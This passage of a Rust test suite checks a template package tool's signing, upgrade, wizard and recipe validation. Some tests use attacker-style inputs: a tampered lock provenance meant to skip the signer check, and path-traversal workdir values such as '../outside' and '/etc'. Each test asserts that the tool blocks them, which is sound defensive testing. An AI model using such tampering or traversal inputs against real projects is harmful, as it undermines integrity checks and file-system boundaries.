        let rng = SystemRandom::new();
        let pkcs8_a = Ed25519KeyPair::generate_pkcs8(&rng).unwrap();
        let kp_a = Ed25519KeyPair::from_pkcs8(pkcs8_a.as_ref()).unwrap();
        let pub_a = B64.encode(kp_a.public_key().as_ref());
        let pkcs8_b = Ed25519KeyPair::generate_pkcs8(&rng).unwrap();

        let pkg_v1 = g.0.join("v1.tplpkg");
        pack_template_signed(
            &src,
            &pkg_v1,
            "imp10-tpl",
            "IMP10",
            "1.0.0",
            "signed v1",
            Some(pkcs8_a.as_ref()),
        )
        .unwrap();
        let dest = g.0.join("app");
        import_template_verified(&pkg_v1, &dest, "IMP10 App", true, std::slice::from_ref(&pub_a))
            .unwrap();

        // Attacker edits editable lock provenance — must NOT unlock signer continuity.
        let lock_path = dest.join(TEMPLATE_LOCK_FILE);
        let mut lock: TemplateLock =
            serde_json::from_str(&fs::read_to_string(&lock_path).unwrap()).unwrap();
        lock.origin_kind = Some("official_builtin".into());
        fs::write(&lock_path, serde_json::to_string_pretty(&lock).unwrap()).unwrap();

        atomic_write_bytes(&src.join("AGENTS.md"), b"# AGENTS v2 for {{project_name}}\n").unwrap();
        let pkg_v2 = g.0.join("v2.tplpkg");
        pack_template_signed(
            &src,
            &pkg_v2,
            "imp10-tpl",
            "IMP10",
            "2.0.0",
            "signed v2 other key",
            Some(pkcs8_b.as_ref()),
        )
        .unwrap();

        let blocked = upgrade_template_with_options(
            &dest,
            &pkg_v2,
            &TemplateUpgradeOptions {
                enforce_same_signer: true,
                allow_signer_change: false,
                trusted_official_origin: false,
                ..Default::default()
            },
        );
        assert!(
            matches!(blocked, Err(PmError::SecurityBlocked(_))),
            "tampered lock.origin_kind=official_builtin must not exempt signer check: {blocked:?}"
        );

        // Index/signed official origin may exempt (trusted_official_origin=true).
        let allowed = upgrade_template_with_options(
            &dest,
            &pkg_v2,
            &TemplateUpgradeOptions {
                enforce_same_signer: true,
                allow_signer_change: false,
                trusted_official_origin: true,
                ..Default::default()
            },
        );
        assert!(
            allowed.is_ok(),
            "trusted_official_origin from index must exempt: {allowed:?}"
        );
    }

    #[test]
    fn imp10_unsigned_to_signed_requires_confirmation() {
        let g = Guard::new("imp10-first-signer");
        let src = g.0.join("src");
        fs::create_dir_all(&src).unwrap();
        seed_minimal_workspace(&src);

        let pkg_unsigned = g.0.join("unsigned.tplpkg");
        pack_template(
            &src,
            &pkg_unsigned,
            "imp10-u2s",
            "IMP10 U2S",
            "1.0.0",
            "unsigned baseline",
        )
        .unwrap();
        let dest = g.0.join("app");
        import_template(&pkg_unsigned, &dest, "U2S App").unwrap();

        let rng = SystemRandom::new();
        let pkcs8 = Ed25519KeyPair::generate_pkcs8(&rng).unwrap();
        atomic_write_bytes(&src.join("AGENTS.md"), b"# AGENTS signed for {{project_name}}\n").unwrap();
        let pkg_signed = g.0.join("signed.tplpkg");
        pack_template_signed(
            &src,
            &pkg_signed,
            "imp10-u2s",
            "IMP10 U2S",
            "1.1.0",
            "first signer",
            Some(pkcs8.as_ref()),
        )
        .unwrap();

        let blocked = upgrade_template_with_options(
            &dest,
            &pkg_signed,
            &TemplateUpgradeOptions {
                enforce_same_signer: true,
                allow_signer_change: false,
                ..Default::default()
            },
        );
        assert!(
            matches!(blocked, Err(PmError::SecurityBlocked(_))),
            "unsigned→signed without confirmation must fail: {blocked:?}"
        );
        let msg = match blocked {
            Err(PmError::SecurityBlocked(m)) => m,
            _ => String::new(),
        };
        assert!(
            msg.contains("首次引入签名者") || msg.contains("允许换签"),
            "expected first-signer confirmation hint, got: {msg}"
        );

        let allowed = upgrade_template_with_options(
            &dest,
            &pkg_signed,
            &TemplateUpgradeOptions {
                enforce_same_signer: true,
                allow_signer_change: true,
                ..Default::default()
            },
        );
        assert!(
            allowed.is_ok(),
            "allow_signer_change must confirm unsigned→signed: {allowed:?}"
        );
    }

    #[test]
    fn t5_minimal_tplpkg_synthesizes_complete_governance_files() {
        let g = Guard::new("t5-minimal");
        let min_src = g.0.join("minimal-src");
        fs::create_dir_all(min_src.join("src")).unwrap();
        atomic_write_bytes(&min_src.join("src/main.py"), b"print('hello')\n").unwrap();

        let pkg = g.0.join("minimal.tplpkg");
        pack_template(&min_src, &pkg, "min-tpl", "Minimal", "1.0.0", "Minimal pkg").unwrap();

        let dest = g.0.join("dest-min");
        let rep = import_template(&pkg, &dest, "Minimal Project").unwrap();
        assert_eq!(rep.project.name, "Minimal Project");

        for required in [
            "AGENTS.md",
            "standards/constitution.md",
            "specs/charter.md",
            "workspace.toml",
            "run.json",
            ".agents/skills/wpmmcc-workflow/SKILL.md",
            "src/main.py",
        ] {
            assert!(
                dest.join(required).is_file(),
                "expected synthesized governance file `{required}`"
            );
        }
        let charter = fs::read_to_string(dest.join("specs/charter.md")).unwrap();
        assert!(charter.contains("Minimal Project"));
        assert!(charter.contains("目标用户"));
        assert!(charter.contains("白话验收标准"));
        let constitution = fs::read_to_string(dest.join("standards/constitution.md")).unwrap();
        assert!(constitution.contains("安全红线"));
        assert!(constitution.contains("角色权限边界"));
    }

    #[test]
    fn n05_upgrade_restricts_managed_paths_to_lock_entries_only() {
        let g = Guard::new("n05-lock-only");
        let src_v1 = g.0.join("src-v1");
        fs::create_dir_all(&src_v1).unwrap();
        seed_minimal_workspace(&src_v1);
        let pkg_v1 = g.0.join("v1.tplpkg");
        pack_template(&src_v1, &pkg_v1, "tpl-n05", "N05", "1.0.0", "v1").unwrap();

        let dest = g.0.join("app");
        import_template(&pkg_v1, &dest, "N05 App").unwrap();

        // Restrict lock.managed_files to ONLY AGENTS.md (simulate user/v1 opting out of run.json management)
        let lock_path = dest.join(TEMPLATE_LOCK_FILE);
        let mut lock: TemplateLock =
            serde_json::from_str(&fs::read_to_string(&lock_path).unwrap()).unwrap();
        lock.managed_files.retain(|k, _| k == "AGENTS.md");
        fs::write(&lock_path, serde_json::to_string_pretty(&lock).unwrap()).unwrap();

        // User customizes run.json
        let custom_run = "{\"schema_version\":\"1.0\",\"targets\":[{\"id\":\"user_owned\",\"label\":\"User\",\"command\":\"echo user\"}]}\n";
        atomic_write_bytes(&dest.join("run.json"), custom_run.as_bytes()).unwrap();

        // v2 updates both AGENTS.md and run.json (both are in default_managed_paths!)
        atomic_write_bytes(&src_v1.join("AGENTS.md"), b"# AGENTS v2\n").unwrap();
        atomic_write_bytes(
            &src_v1.join("run.json"),
            b"{\"schema_version\":\"1.0\",\"targets\":[{\"id\":\"template_override\",\"label\":\"Override\",\"command\":\"echo tpl\"}]}\n",
        )
        .unwrap();
        let pkg_v2 = g.0.join("v2.tplpkg");
        pack_template(&src_v1, &pkg_v2, "tpl-n05", "N05", "2.0.0", "v2").unwrap();

        let upg = upgrade_template(&dest, &pkg_v2).unwrap();
        assert!(upg.updated_files.iter().any(|p| p == "AGENTS.md"));
        assert!(
            !upg.updated_files.iter().any(|p| p == "run.json"),
            "run.json was NOT in lock.managed_files and MUST NOT be overwritten"
        );
        assert!(upg.pending_managed_paths.iter().any(|p| p == "run.json"));
        assert!(!upg.fully_applied);
        assert_eq!(fs::read_to_string(dest.join("run.json")).unwrap(), custom_run);
        assert!(
            upg.conflict_warnings
                .iter()
                .any(|w| w.contains("run.json")),
            "expected warning for newly-requested unmanaged path run.json, got: {:?}",
            upg.conflict_warnings
        );

        // Lock version stays at 1.0.0 until pending managed paths are resolved
        let lock_mid: TemplateLock =
            serde_json::from_str(&fs::read_to_string(&lock_path).unwrap()).unwrap();
        assert_eq!(lock_mid.template_version, "1.0.0");
        assert_eq!(lock_mid.pending_target_version.as_deref(), Some("2.0.0"));
    }

    #[test]
    fn n05_upgrade_preserves_minimal_unmanaged_disk_run_json() {
        let g = Guard::new("n05-minimal-unmanaged-run");
        let src_v1 = g.0.join("src-v1");
        fs::create_dir_all(&src_v1).unwrap();
        seed_minimal_workspace(&src_v1);
        let pkg_v1 = g.0.join("v1.tplpkg");
        pack_template(&src_v1, &pkg_v1, "tpl-n05-min", "N05 Min", "1.0.0", "v1").unwrap();

        let dest = g.0.join("app");
        import_template(&pkg_v1, &dest, "N05 Min App").unwrap();

        // Remove run.json from lock.managed_files so it is unmanaged on disk
        let lock_path = dest.join(TEMPLATE_LOCK_FILE);
        let mut lock: TemplateLock =
            serde_json::from_str(&fs::read_to_string(&lock_path).unwrap()).unwrap();
        lock.managed_files.retain(|k, _| k == "AGENTS.md");
        fs::write(&lock_path, serde_json::to_string_pretty(&lock).unwrap()).unwrap();

        // User maintains a minimal legacy/unmanaged run.json missing strict RunTargetDef fields
        let minimal_user_run = "{\"schema_version\":\"1.0\",\"targets\":[{\"id\":\"user_owned_n05\"}]}\n";
        atomic_write_bytes(&dest.join("run.json"), minimal_user_run.as_bytes()).unwrap();

        // v2 updates both AGENTS.md and valid run.json
        atomic_write_bytes(&src_v1.join("AGENTS.md"), b"# AGENTS v2\n").unwrap();
        atomic_write_bytes(
            &src_v1.join("run.json"),
            b"{\"schema_version\":\"1.0\",\"targets\":[{\"id\":\"template_clobber_n05\",\"label\":\"Clobber Target\",\"command\":\"echo clobber\"}]}\n",
        )
        .unwrap();
        let pkg_v2 = g.0.join("v2.tplpkg");
        pack_template(&src_v1, &pkg_v2, "tpl-n05-min", "N05 Min", "2.0.0", "v2").unwrap();

        let upg = upgrade_template(&dest, &pkg_v2).unwrap();
        assert!(upg.updated_files.iter().any(|p| p == "AGENTS.md"));
        assert!(!upg.updated_files.iter().any(|p| p == "run.json"));
        assert!(upg.pending_managed_paths.iter().any(|p| p == "run.json"));
        assert!(!upg.fully_applied);
        assert_eq!(
            fs::read_to_string(dest.join("run.json")).unwrap(),
            minimal_user_run
        );
        assert!(upg.conflict_warnings.iter().any(|w| w.contains("run.json")));
    }

    #[test]
    fn tl04_invalid_recipes_in_tplpkg_are_rejected_before_writing_any_disk_file() {
        let g = Guard::new("tl04-invalid-recipe");
        let src = g.0.join("src-bad");
        fs::create_dir_all(&src).unwrap();
        seed_minimal_workspace(&src);

        // 1. Bad workspace.toml (unsupported provider `pixi` + unknown field `internal_port`)
        atomic_write_bytes(
            &src.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n\n[[services]]\nid = \"api\"\nlabel = \"API\"\nprovider = \"pixi\"\ninternal_port = 8000\n",
        )
        .unwrap();
        let pkg_bad_ws = g.0.join("bad-ws.tplpkg");
        pack_template(&src, &pkg_bad_ws, "bad-ws", "Bad WS", "1.0.0", "bad").unwrap();

        let preview_ws = preview_template(&pkg_bad_ws).unwrap();
        assert!(!preview_ws.recipe_valid);
        assert!(!preview_ws.safe_to_import);
        assert!(preview_ws.safety_warnings.iter().any(|w| w.contains("workspace.toml")));

        let dest_ws = g.0.join("dest-bad-ws");
        let err_ws = import_template(&pkg_bad_ws, &dest_ws, "Will Fail").unwrap_err();
        assert!(matches!(err_ws, PmError::SecurityBlocked(_)));
        assert!(!dest_ws.exists(), "invalid template MUST NOT create or write destination dir!");

        // 2. Valid workspace.toml + run.json referencing undeclared service_id -> rejected!
        atomic_write_bytes(
            &src.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n\n[[services]]\nid = \"web\"\nlabel = \"Web\"\nprovider = \"mise\"\n",
        )
        .unwrap();
        atomic_write_bytes(
            &src.join("run.json"),
            b"{\"schema_version\":\"1.0\",\"targets\":[{\"id\":\"t1\",\"label\":\"T1\",\"command\":\"echo ok\",\"service_id\":\"ghost_svc\"}]}\n",
        )
        .unwrap();
        let pkg_bad_run = g.0.join("bad-run.tplpkg");
        pack_template(&src, &pkg_bad_run, "bad-run", "Bad Run", "1.0.0", "bad run").unwrap();

        let preview_run = preview_template(&pkg_bad_run).unwrap();
        assert!(!preview_run.recipe_valid);
        assert!(!preview_run.safe_to_import);
        assert!(preview_run.safety_warnings.iter().any(|w| w.contains("ghost_svc")));

        let dest_run = g.0.join("dest-bad-run");
        assert!(matches!(
            import_template(&pkg_bad_run, &dest_run, "Fail Run"),
            Err(PmError::SecurityBlocked(_))
        ));
        assert!(!dest_run.exists());
    }

    #[test]
    fn tl06_tl07_tl08_tl09_wizard_clean_skeleton_deploy_managed_and_conflict_workflow() {
        let g = Guard::new("tl06-09");
        let author_dir = g.0.join("author-proj");
        fs::create_dir_all(author_dir.join("deploy")).unwrap();
        fs::create_dir_all(author_dir.join("board")).unwrap();
        fs::create_dir_all(author_dir.join("issues")).unwrap();
        fs::create_dir_all(author_dir.join("decisions")).unwrap();
        fs::create_dir_all(author_dir.join("changes/CHG-001")).unwrap();
        fs::create_dir_all(author_dir.join("specs")).unwrap();
        fs::create_dir_all(author_dir.join("standards")).unwrap();
        fs::create_dir_all(author_dir.join("src")).unwrap();

        let author_proj = WpmmccProject {
            schema_version: "1.0".into(),
            project_id: "proj_author123".into(),
            slug: "author-shop".into(),
            name: "Author Shop".into(),
            profile: ProjectProfile::Web,
            mode: ProjectMode::DevLocal,
            governance_level: "soft_advisory".into(),
            created_at: Utc::now().to_rfc3339(),
            spec_frozen: false,
            code_baseline: None,
        };
        atomic_write_bytes(
            &author_dir.join("wpmmcc.json"),
            serde_json::to_string_pretty(&author_proj).unwrap().as_bytes(),
        )
        .unwrap();
        atomic_write_bytes(&author_dir.join("board/TASK-1.json"), b"{}").unwrap();
        atomic_write_bytes(&author_dir.join("issues/ISS-1.json"), b"{}").unwrap();
        atomic_write_bytes(&author_dir.join("decisions/DEC-1.json"), b"{}").unwrap();
        atomic_write_bytes(&author_dir.join("changes/CHG-001/delta.json"), b"{}").unwrap();

        atomic_write_bytes(
            &author_dir.join("AGENTS.md"),
            b"# AGENTS for Author Shop ({{db_engine}})\nRule v1\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author_dir.join("specs/charter.md"),
            b"# Charter Author Shop\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author_dir.join("standards/constitution.md"),
            b"# Constitution Author Shop\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author_dir.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n\n[[services]]\nid = \"web\"\nlabel = \"Author Shop Web\"\nprovider = \"mise\"\nhealth_url = \"https://author-shop.localhost/health\"\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author_dir.join("deploy/docker-compose.yml"),
            b"services:\n  app:\n    image: alpine:3.20\n    environment:\n      DB_ENGINE: {{db_engine}}\n      SITE: {{PROJECT_SLUG}}\n",
        )
        .unwrap();
        atomic_write_bytes(&author_dir.join("src/index.ts"), b"export const ok = true;\n").unwrap();
        atomic_write_bytes(
            &author_dir.join("wizard.schema.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "type": "object",
                "required": ["db_engine"],
                "properties": {
                    "db_engine": {
                        "type": "string",
                        "title": "数据库引擎",
                        "enum": ["postgres", "mariadb"],
                        "default": "postgres"
                    },
                    "region": {
                        "type": "string",
                        "title": "区域",
                        "default": "cn"
                    }
                }
            }))
            .unwrap()
            .as_bytes(),
        )
        .unwrap();

        // TL-09 & TL-07: Pack v1 with clean_skeleton=true & include_deploy_managed=true
        let pkg_v1 = g.0.join("clean-v1.tplpkg");
        let pack_opts = TemplatePackOptions {
            clean_skeleton: true,
            extra_managed_paths: vec![],
            include_deploy_managed: true,
            migrations: None,
            ..Default::default()
        };
        let m1 = pack_template_with_options(
            &author_dir,
            &pkg_v1,
            "clean-shop",
            "Clean Shop",
            "1.0.0",
            "v1",
            None,
            &pack_opts,
        )
        .unwrap();
        assert!(m1.managed_paths.iter().any(|p| p == "deploy/docker-compose.yml"));

        let prev = preview_template(&pkg_v1).unwrap();
        assert!(prev.safe_to_import && prev.recipe_valid);
        assert!(prev.wizard_fields.iter().any(|f| f.key == "db_engine" && f.required));
        // Author history & wpmmcc.json MUST be stripped in clean_skeleton mode!
        for stripped in [
            "wpmmcc.json",
            "board/TASK-1.json",
            "issues/ISS-1.json",
            "decisions/DEC-1.json",
            "changes/CHG-001/delta.json",
        ] {
            assert!(!prev.files.iter().any(|f| f == stripped), "{stripped} leaked into clean skeleton");
        }

        // TL-06: Invalid wizard option rejected before writing!
        let dest_bad_opt = g.0.join("dest-bad-opt");
        let mut bad_ans = BTreeMap::new();
        bad_ans.insert("db_engine".into(), "oracle".into());
        assert!(matches!(
            import_template_with_wizard(
                &pkg_v1,
                &dest_bad_opt,
                "Customer Shop",
                &[],
                &TemplateImportOptions {
                    overwrite: false,
                    require_signature: false,
                    wizard_answers: bad_ans,
                    ..Default::default()
                }
            ),
            Err(PmError::InvalidParam(_))
        ));
        assert!(!dest_bad_opt.exists());

        // Valid import with wizard answer `db_engine=mariadb`
        let dest = g.0.join("customer-shop");
        let mut ans = BTreeMap::new();
        ans.insert("db_engine".into(), "mariadb".into());
        let imp = import_template_with_wizard(
            &pkg_v1,
            &dest,
            "Customer Shop",
            &[],
            &TemplateImportOptions {
                overwrite: false,
                require_signature: false,
                wizard_answers: ans,
                ..Default::default()
            },
        )
        .unwrap();
        assert_eq!(imp.project.name, "Customer Shop");

        // Parameterized governance files now reflect Customer Shop & customer-shop & mariadb!
        let agents_v1 = fs::read_to_string(dest.join("AGENTS.md")).unwrap();
        assert!(agents_v1.contains("Customer Shop") && agents_v1.contains("mariadb"), "agents={agents_v1}");
        assert!(!agents_v1.contains("Author Shop"), "author name leaked: {agents_v1}");
        let ws_v1 = fs::read_to_string(dest.join("workspace.toml")).unwrap();
        assert!(ws_v1.contains("https://customer-shop.localhost/health"), "ws={ws_v1}");
        let compose_v1 = fs::read_to_string(dest.join("deploy/docker-compose.yml")).unwrap();
        assert!(compose_v1.contains("DB_ENGINE: mariadb") && compose_v1.contains("SITE: customer-shop"), "compose={compose_v1}");

        // User edits AGENTS.md locally; author releases v2 updating AGENTS.md, deploy/docker-compose.yml, and adding deploy/Caddyfile
        atomic_write_bytes(&dest.join("AGENTS.md"), b"# My Custom AGENTS\n").unwrap();
        atomic_write_bytes(
            &author_dir.join("AGENTS.md"),
            b"# AGENTS v2 for Author Shop ({{db_engine}} / {{region}})\nRule v2\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author_dir.join("deploy/docker-compose.yml"),
            b"services:\n  app:\n    image: alpine:3.21\n    environment:\n      DB_ENGINE: {{db_engine}}\n      REGION: {{region}}\n",
        )
        .unwrap();
        atomic_write_bytes(&author_dir.join("deploy/Caddyfile"), b":8080 {\n  respond \"ok\"\n}\n").unwrap();

        let pkg_v2 = g.0.join("clean-v2.tplpkg");
        pack_template_with_options(
            &author_dir,
            &pkg_v2,
            "clean-shop",
            "Clean Shop",
            "2.0.0",
            "v2",
            None,
            &pack_opts,
        )
        .unwrap();

        // First upgrade (no accept flags):
        // - Unmodified deploy/docker-compose.yml auto-updated WITH persisted `db_engine=mariadb`!
        // - Modified AGENTS.md preserved + AGENTS.md.template-new created with diff_preview!
        // - New deploy/Caddyfile NOT written yet -> pending_managed_paths!
        // - fully_applied == false, lock stays at 1.0.0 with pending_target_version = Some("2.0.0")!
        let upg1 = upgrade_template(&dest, &pkg_v2).unwrap();
        assert!(!upg1.fully_applied);
        assert!(upg1.updated_files.iter().any(|p| p == "deploy/docker-compose.yml"));
        let compose_v2 = fs::read_to_string(dest.join("deploy/docker-compose.yml")).unwrap();
        assert!(compose_v2.contains("alpine:3.21") && compose_v2.contains("DB_ENGINE: mariadb") && compose_v2.contains("REGION: cn"));
        assert_eq!(fs::read_to_string(dest.join("AGENTS.md")).unwrap(), "# My Custom AGENTS\n");
        assert!(dest.join("AGENTS.md.template-new").is_file());
        assert_eq!(upg1.conflicted_files.len(), 1);
        assert!(upg1.conflicted_files[0].diff_preview.contains("-# My Custom AGENTS"));
        assert!(upg1.pending_managed_paths.iter().any(|p| p == "deploy/Caddyfile"));
        assert!(!dest.join("deploy/Caddyfile").exists());

        let lock_mid: TemplateLock =
            serde_json::from_str(&fs::read_to_string(dest.join(TEMPLATE_LOCK_FILE)).unwrap())
                .unwrap();
        assert_eq!(lock_mid.template_version, "1.0.0");
        assert_eq!(lock_mid.pending_target_version.as_deref(), Some("2.0.0"));

        // Second upgrade: accept conflict AGENTS.md + accept new managed path deploy/Caddyfile + override region=us
        let mut override_ans = BTreeMap::new();
        override_ans.insert("region".into(), "us".into());
        let upg2 = upgrade_template_with_options(
            &dest,
            &pkg_v2,
            &TemplateUpgradeOptions {
                accept_conflicts: vec!["AGENTS.md".into()],
                accept_new_managed_paths: vec!["deploy/Caddyfile".into()],
                wizard_answers: override_ans,
                ..Default::default()
            },
        )
        .unwrap();
        assert!(upg2.fully_applied, "expected fully_applied: {upg2:?}");
        assert!(upg2.conflicted_files.is_empty());
        assert!(upg2.pending_managed_paths.is_empty());
        assert!(!dest.join("AGENTS.md.template-new").exists(), ".template-new must be cleaned up");
        assert!(dest.join("deploy/Caddyfile").is_file());
        let agents_v2 = fs::read_to_string(dest.join("AGENTS.md")).unwrap();
        assert!(agents_v2.contains("Customer Shop (mariadb / us)"), "agents_v2={agents_v2}");

        let lock_done: TemplateLock =
            serde_json::from_str(&fs::read_to_string(dest.join(TEMPLATE_LOCK_FILE)).unwrap())
                .unwrap();
        assert_eq!(lock_done.template_version, "2.0.0");
        assert_eq!(lock_done.pending_target_version, None);
        assert!(lock_done.pending_managed_paths.is_empty());
        assert_eq!(lock_done.wizard_answers.get("region").map(String::as_str), Some("us"));
        assert_eq!(lock_done.wizard_answers.get("db_engine").map(String::as_str), Some("mariadb"));
    }

    #[test]
    fn m07_quoted_backslash_newline_wizard_answers_produce_valid_toml_and_json_on_import_and_upgrade()
    {
        let g = Guard::new("m07-escape");
        let author_v1 = g.0.join("author-v1");
        fs::create_dir_all(&author_v1).unwrap();
        atomic_write_bytes(
            &author_v1.join("workspace.toml"),
            concat!(
                "schema_version = \"1.0\"\n",
                "profile = \"web\"\n\n",
                "[[services]]\n",
                "id = \"web\"\n",
                "label = \"{{display_label}}\"\n",
                "provider = \"mise\"\n",
                "workdir = \".\"\n",
                "health_url = 'http://127.0.0.1:{{port}}/{{literal_label}}'\n",
            )
            .as_bytes(),
        )
        .unwrap();
        atomic_write_bytes(
            &author_v1.join("run.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "schema_version": "1.0",
                "targets": [
                    {
                        "id": "smoke",
                        "label": "Task {{display_label}} ({{project_name}})",
                        "service_id": "web",
                        "command": "echo {{mode}}",
                        "inputs": [
                            {"name": "mode", "label": "Mode", "type": "string", "required": true}
                        ]
                    }
                ]
            }))
            .unwrap()
            .as_bytes(),
        )
        .unwrap();
        atomic_write_bytes(
            &author_v1.join("wizard.schema.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "type": "object",
                "required": ["display_label", "literal_label"],
                "properties": {
                    "display_label": {"type": "string", "title": "Label"},
                    "literal_label": {"type": "string", "title": "Literal"}
                }
            }))
            .unwrap()
            .as_bytes(),
        )
        .unwrap();

        let pkg_v1 = g.0.join("esc-v1.tplpkg");
        let pack_opts = TemplatePackOptions {
            clean_skeleton: true,
            extra_managed_paths: vec![],
            include_deploy_managed: false,
            migrations: None,
            ..Default::default()
        };
        pack_template_with_options(
            &author_v1,
            &pkg_v1,
            "esc-tpl",
            "EscTpl",
            "1.0.0",
            "v1",
            None,
            &pack_opts,
        )
        .unwrap();

        let dest = g.0.join("dest");
        let mut ans = BTreeMap::new();
        // IMP-11: answers must not contain raw newlines; still cover quotes + backslashes.
        ans.insert(
            "display_label".into(),
            "Customer \"Quoted\" Line2\\path".into(),
        );
        ans.insert("literal_label".into(), "Bob's \"App\"".into());

        import_template_with_wizard(
            &pkg_v1,
            &dest,
            "My \"Quoted\" App",
            &[],
            &TemplateImportOptions {
                overwrite: false,
                require_signature: false,
                wizard_answers: ans,
                ..Default::default()
            },
        )
        .unwrap();

        let ws_raw = fs::read_to_string(dest.join("workspace.toml")).unwrap();
        let recipe = wpmmcc_env_providers::parse_and_validate_workspace_recipe(&ws_raw)
            .expect("rendered workspace.toml must be valid TOML");
        assert_eq!(recipe.services[0].label, "Customer \"Quoted\" Line2\\path");
        assert_eq!(
            recipe.services[0].health_url.as_deref(),
            Some("http://127.0.0.1:{{port}}/Bob's \"App\"")
        );

        let run_raw = fs::read_to_string(dest.join("run.json")).unwrap();
        let run_json: serde_json::Value =
            serde_json::from_str(&run_raw).expect("rendered run.json must be valid JSON");
        assert_eq!(
            run_json["targets"][0]["label"].as_str(),
            Some("Task Customer \"Quoted\" Line2\\path (My \"Quoted\" App)")
        );
        assert_eq!(
            run_json["targets"][0]["command"].as_str(),
            Some("echo {{mode}}")
        );

        // Upgrade v2 with another escaped answer
        let pkg_v2 = g.0.join("esc-v2.tplpkg");
        pack_template_with_options(
            &author_v1,
            &pkg_v2,
            "esc-tpl",
            "EscTpl",
            "2.0.0",
            "v2",
            None,
            &pack_opts,
        )
        .unwrap();
        let mut upg_ans = BTreeMap::new();
        upg_ans.insert("display_label".into(), "V2 \"Escaped\"\\dir".into());
        upgrade_template_with_options(
            &dest,
            &pkg_v2,
            &TemplateUpgradeOptions {
                accept_conflicts: vec!["workspace.toml".into(), "run.json".into()],
                accept_new_managed_paths: vec![],
                wizard_answers: upg_ans,
                ..Default::default()
            },
        )
        .unwrap();
        let ws_v2 = wpmmcc_env_providers::load_workspace_recipe(&dest)
            .expect("upgraded workspace.toml must be valid TOML");
        assert_eq!(ws_v2.services[0].label, "V2 \"Escaped\"\\dir");
        let run_v2: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(dest.join("run.json")).unwrap())
                .expect("upgraded run.json must be valid JSON");
        assert_eq!(
            run_v2["targets"][0]["label"].as_str(),
            Some("Task V2 \"Escaped\"\\dir (My \"Quoted\" App)")
        );
    }

    #[test]
    fn m07_invalid_post_render_recipe_fails_with_zero_partial_disk_writes_on_import_and_upgrade() {
        let g = Guard::new("m07-atomic");
        let author_v1 = g.0.join("author-v1");
        fs::create_dir_all(author_v1.join("src")).unwrap();
        atomic_write_bytes(
            &author_v1.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n\n[[services]]\nid = \"web\"\nlabel = \"Web\"\nprovider = \"mise\"\nworkdir = \".\"\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author_v1.join("run.json"),
            br#"{"schema_version":"1.0","targets":[{"id":"t","label":"T","command":"echo hi","service_id":"web","workdir":"{{target_workdir}}"}]}"#,
        )
        .unwrap();
        atomic_write_bytes(&author_v1.join("AGENTS.md"), b"# V1 AGENTS\n").unwrap();
        atomic_write_bytes(&author_v1.join("src/app.ts"), b"export const v = 1;\n").unwrap();
        atomic_write_bytes(
            &author_v1.join("wizard.schema.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "type": "object",
                "required": ["target_workdir"],
                "properties": {
                    "target_workdir": {"type": "string", "title": "Workdir", "default": "."}
                }
            }))
            .unwrap()
            .as_bytes(),
        )
        .unwrap();

        let pkg_v1 = g.0.join("v1.tplpkg");
        let pack_opts = TemplatePackOptions {
            clean_skeleton: true,
            extra_managed_paths: vec![],
            include_deploy_managed: false,
            migrations: None,
            ..Default::default()
        };
        pack_template_with_options(
            &author_v1,
            &pkg_v1,
            "atomic-tpl",
            "Atomic",
            "1.0.0",
            "v1",
            None,
            &pack_opts,
        )
        .unwrap();

        let prev = preview_template(&pkg_v1).unwrap();
        assert!(prev.safe_to_import && prev.recipe_valid);

        // 1. Invalid post-render workdir `../outside` MUST fail with zero disk writes on import
        let dest_new = g.0.join("dest-new");
        let mut bad_ans = BTreeMap::new();
        bad_ans.insert("target_workdir".into(), "../outside".into());
        let err = import_template_with_wizard(
            &pkg_v1,
            &dest_new,
            "Bad Import",
            &[],
            &TemplateImportOptions {
                overwrite: false,
                require_signature: false,
                wizard_answers: bad_ans,
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(matches!(err, PmError::InvalidParam(_)), "err={err:?}");
        assert!(
            !dest_new.exists(),
            "dest_new must NOT be created when post-render validation fails"
        );

        // 2. Valid import, then invalid post-render upgrade MUST leave project and checkpoints untouched
        let dest_live = g.0.join("dest-live");
        let mut good_ans = BTreeMap::new();
        good_ans.insert("target_workdir".into(), "src".into());
        import_template_with_wizard(
            &pkg_v1,
            &dest_live,
            "Live App",
            &[],
            &TemplateImportOptions {
                overwrite: false,
                require_signature: false,
                wizard_answers: good_ans,
                ..Default::default()
            },
        )
        .unwrap();
        let cp_before = checkpoint::list_checkpoints(&dest_live).len();
        let agents_before = fs::read_to_string(dest_live.join("AGENTS.md")).unwrap();

        atomic_write_bytes(&author_v1.join("AGENTS.md"), b"# V2 AGENTS\n").unwrap();
        let pkg_v2 = g.0.join("v2.tplpkg");
        pack_template_with_options(
            &author_v1,
            &pkg_v2,
            "atomic-tpl",
            "Atomic",
            "2.0.0",
            "v2",
            None,
            &pack_opts,
        )
        .unwrap();

        let mut bad_upg_ans = BTreeMap::new();
        bad_upg_ans.insert("target_workdir".into(), "/etc".into());
        let upg_err = upgrade_template_with_options(
            &dest_live,
            &pkg_v2,
            &TemplateUpgradeOptions {
                accept_conflicts: vec![],
                accept_new_managed_paths: vec![],
                wizard_answers: bad_upg_ans,
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(matches!(upg_err, PmError::InvalidParam(_)), "upg_err={upg_err:?}");
        assert_eq!(
            checkpoint::list_checkpoints(&dest_live).len(),
            cp_before,
            "no checkpoint should be created on post-render validation failure"
        );
        assert_eq!(
            fs::read_to_string(dest_live.join("AGENTS.md")).unwrap(),
            agents_before
        );
        assert!(!dest_live.join("AGENTS.md.template-new").exists());
    }

    #[test]
    fn m08_template_preflight_and_import_reject_unknown_run_target_fields() {
        let g = Guard::new("m08-tpl");
        let author = g.0.join("author");
        fs::create_dir_all(&author).unwrap();
        atomic_write_bytes(
            &author.join("workspace.toml"),
